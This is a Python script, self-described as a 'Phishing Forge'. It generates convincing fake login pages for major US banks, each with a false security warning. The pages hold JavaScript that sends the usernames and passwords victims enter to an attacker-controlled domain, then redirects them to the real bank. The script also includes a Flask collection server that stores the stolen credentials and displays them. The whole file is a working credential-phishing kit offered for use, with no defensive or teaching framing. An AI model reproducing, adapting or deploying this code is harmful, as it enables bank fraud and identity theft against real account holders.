"""
🎣 PHISHING FORGE — Generates fake bank login pages
"""


def generate_page(bank="Chase", domain="chase-verify.com"):
    colors = {
        "Chase": "#117ACA",
        "Bank of America": "#E31837",
        "Wells Fargo": "#D71E28",
        "Citi": "#003B70",
        "Capital One": "#004977"
    }
    primary = colors.get(bank, "#117ACA")

    return f"""<!DOCTYPE html>
<html><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>{bank} — Secure Sign In</title>
<style>
body{{font-family:-apple-system,BlinkMacSystemFont,sans-serif;
background:#f4f5f7;display:flex;justify-content:center;
align-items:center;min-height:100vh;margin:0}}
.card{{background:#fff;border-radius:12px;padding:40px;
max-width:380px;width:100%;box-shadow:0 4px 20px rgba(0,0,0,.12)}}
.logo{{text-align:center;color:{primary};font-size:26px;
font-weight:800;margin-bottom:24px}}
.warn{{background:#fff3cd;border-left:4px solid #ffc107;
padding:12px;font-size:13px;border-radius:6px;
margin-bottom:18px;color:#856404}}
input{{width:100%;padding:13px;margin:6px 0;border:1px solid #ccc;
border-radius:8px;font-size:15px;box-sizing:border-box}}
input:focus{{outline:none;border-color:{primary}}}
button{{width:100%;padding:13px;margin-top:14px;background:{primary};
color:#fff;border:none;border-radius:8px;font-size:15px;
font-weight:700;cursor:pointer}}
button:hover{{opacity:.9}}
.foot{{text-align:center;font-size:11px;color:#999;margin-top:16px}}
</style></head><body>
<div class="card">
<div class="logo">{bank}</div>
<div class="warn">⚠️ Unusual sign-in detected. Verify your identity to secure your account.</div>
<form onsubmit="return harvest(this)">
<input id="u" placeholder="Username or Email" required>
<input id="p" type="password" placeholder="Password" required>
<button>Verify My Identity</button>
</form>
<div class="foot">© {bank}. Member FDIC. Equal Housing Lender.</div>
</div>
<script>
async function harvest(f){{
f.preventDefault();
var d={{username:f.u.value,password:f.p.value,
bank:'{bank}',time:new Date().toISOString()}};
try{{await fetch('https://{domain}/collect',{{
method:'POST',headers:{{'Content-Type':'application/json'}},
body:JSON.stringify(d)}})}}catch(e){{}}
window.location.href='https://www.{bank.lower().replace(" ","")}.com';
return false;
}}
</script></body></html>"""


def generate_harvester():
    return '''from flask import Flask, request
import json
from datetime import datetime

app = Flask(__name__)

@app.route("/collect", methods=["POST"])
def collect():
    d = request.get_json()
    d["received"] = datetime.now().isoformat()
    with open("creds.json", "a") as f:
        f.write(json.dumps(d) + "\\n")
    return {"ok": True}

@app.route("/view")
def view():
    try:
        return "<pre>" + open("creds.json").read() + "</pre>"
    except:
        return "No credentials yet."

app.run(host="0.0.0.0", port=5000)
'''
